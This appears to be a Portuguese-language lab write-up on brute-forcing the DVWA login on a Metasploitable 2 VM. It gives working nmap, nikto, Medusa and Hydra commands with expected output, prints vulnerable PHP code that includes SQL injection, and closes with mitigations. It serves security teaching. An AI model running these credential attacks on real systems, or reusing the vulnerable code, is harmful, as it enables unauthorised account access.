# Cenário 2 — Força Bruta em Formulário Web (DVWA)

## Visão Geral

| Item | Detalhe |
|---|---|
| **Objetivo** | Quebrar autenticação do DVWA via força bruta em formulário web |
| **Ferramentas** | Medusa (HTTP Basic) + Hydra (HTTP Form) |
| **Serviço Alvo** | Apache 2.2.8 / DVWA — porta 80 |
| **VM Atacante** | Kali Linux — 192.168.56.101 |
| **VM Alvo** | Metasploitable 2 — 192.168.56.102 |

---

## Etapa 1 — Reconhecimento do Serviço Web

```bash
# Verificar o serviço HTTP
nmap -sV -p 80 192.168.56.102
```

**Saída:**
```
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.2.8 ((Ubuntu) DAV/2)
```

```bash
# Identificar aplicações web com Nikto
nikto -h http://192.168.56.102
```

---

## Etapa 2 — Preparar o DVWA

### 2.1 Acessar o DVWA

1. No navegador do Kali: `http://192.168.56.102/dvwa`
2. Login inicial: `admin` / `password`
3. Navegar para **DVWA Security** → Configurar para **Low**
4. Ir para **Brute Force** no menu lateral

### 2.2 Entender o Formulário

Ao inspecionar a página de Brute Force do DVWA (nível Low), observamos:

- **URL:** `http://192.168.56.102/dvwa/vulnerabilities/brute/`
- **Método:** GET
- **Parâmetros:** `username`, `password`, `Login`
- **Cookie necessário:** `PHPSESSID` + `security=low`
- **Mensagem de falha:** `"Username and/or password incorrect."`

```bash
# Capturar o cookie de sessão (após login manual)
# Usar o Developer Tools do navegador (F12) → Application → Cookies
# Exemplo: PHPSESSID=abc123def456
```

---

## Etapa 3 — Ataque com Medusa (HTTP Basic Auth)

O Medusa suporta autenticação HTTP Basic nativamente:

```bash
# Medusa contra HTTP Basic Auth
medusa -h 192.168.56.102 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M http -m DIR:/dvwa -t 4 -f -v 4
```

### Parâmetros

| Parâmetro | Descrição |
|---|---|
| `-M http` | Módulo HTTP |
| `-m DIR:/dvwa` | Diretório alvo para autenticação |

> **Limitação:** O Medusa funciona bem com HTTP Basic Auth, mas o DVWA utiliza autenticação via formulário HTML (HTTP GET/POST). Para formulários, o **Hydra** é mais adequado.

---

## Etapa 4 — Ataque com Hydra (HTTP GET Form)

O Hydra oferece suporte específico para formulários web:

```bash
# Capturar o PHPSESSID antes (substitua pelo seu cookie real)
# Exemplo: PHPSESSID=g7h8i9j0k1l2m3n4

hydra -l admin -P wordlists/senhas.txt 192.168.56.102 http-get-form \
  "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect:H=Cookie: PHPSESSID=<SEU_COOKIE>; security=low"
```

### Explicação dos Parâmetros

| Componente | Descrição |
|---|---|
| `-l admin` | Usuário fixo para testar |
| `-P wordlists/senhas.txt` | Wordlist de senhas |
| `http-get-form` | Módulo para formulários HTTP GET |
| Primeiro campo (`:`) | Caminho do formulário |
| Segundo campo (`:`) | Parâmetros com `^USER^` e `^PASS^` como placeholders |
| Terceiro campo (`:`) | String que indica falha no login |
| `H=Cookie:...` | Header com o cookie de sessão |

### Saída Esperada

```
Hydra v9.5 (c) 2023 by van Hauser/THC
[DATA] max 16 tasks per 1 server, overall 16 tasks
[DATA] attacking http-get-form://192.168.56.102:80/dvwa/vulnerabilities/brute/
[80][http-get-form] host: 192.168.56.102   login: admin   password: password
1 of 1 target successfully completed, 1 valid password found
```

**Credencial encontrada:** `admin` / `password`

---

## Etapa 5 — Análise do Código Vulnerável (DVWA Low)

O código-fonte do DVWA no nível **Low** não possui nenhuma proteção:

```php
<?php
// Código simplificado do DVWA - Brute Force (Low)
if( isset( $_GET[ 'Login' ] ) ) {
    $user = $_GET[ 'username' ];
    $pass = $_GET[ 'password' ];
    $pass = md5( $pass );

    $query  = "SELECT * FROM `users` WHERE user = '$user' AND password = '$pass';";
    $result = mysqli_query($GLOBALS["___mysqli_ston"], $query);

    if( $result && mysqli_num_rows( $result ) == 1 ) {
        echo "<p>Welcome to the password protected area {$user}</p>";
    } else {
        echo "<p>Username and/or password incorrect.</p>";
    }
}
?>
```

### Vulnerabilidades identificadas:

1. ❌ **Sem rate limiting** — Permite tentativas ilimitadas
2. ❌ **Sem CAPTCHA** — Nenhum desafio anti-bot
3. ❌ **Sem lockout de conta** — A conta nunca é bloqueada
4. ❌ **SQL Injection** — Parâmetros não sanitizados (`$user` direto na query)
5. ❌ **Método GET** — Credenciais aparecem na URL e nos logs do servidor
6. ❌ **Sem token CSRF** — Formulário não usa proteção contra CSRF

---

## Etapa 6 — Comparação entre Níveis de Segurança

| Proteção | Low | Medium | High | Impossible |
|---|---|---|---|---|
| Rate Limiting | ❌ | ✅ (sleep 2s) | ✅ (sleep aleatório) | ✅ |
| CAPTCHA | ❌ | ❌ | ❌ | ✅ |
| Token CSRF | ❌ | ❌ | ✅ | ✅ |
| Account Lockout | ❌ | ❌ | ❌ | ✅ (15 min) |
| PDO/Prepared Stmt | ❌ | ❌ | ❌ | ✅ |

---

## Mitigação

### No nível da aplicação:

```python
# Exemplo de proteção: Rate limiting com Python/Flask
from flask_limiter import Limiter

limiter = Limiter(app, default_limits=["5 per minute"])

@app.route('/login', methods=['POST'])
@limiter.limit("5 per minute")
def login():
    # Lógica de autenticação
    pass
```

### No nível do servidor:

```bash
# ModSecurity no Apache — bloquear brute force
SecRule IP:bf_counter "@ge 5" "id:1001,phase:1,deny,msg:'Brute force detected'"
```

### Recomendações completas:

| Medida | Prioridade |
|---|---|
| Implementar CAPTCHA | 🔴 Alta |
| Usar tokens CSRF | 🔴 Alta |
| Rate limiting (5 tentativas/min) | 🔴 Alta |
| Account lockout (15 min após 5 falhas) | 🟡 Média |
| Usar POST em vez de GET para login | 🟡 Média |
| WAF (Web Application Firewall) | 🟢 Desejável |
| MFA (Multi-Factor Authentication) | 🟢 Desejável |

---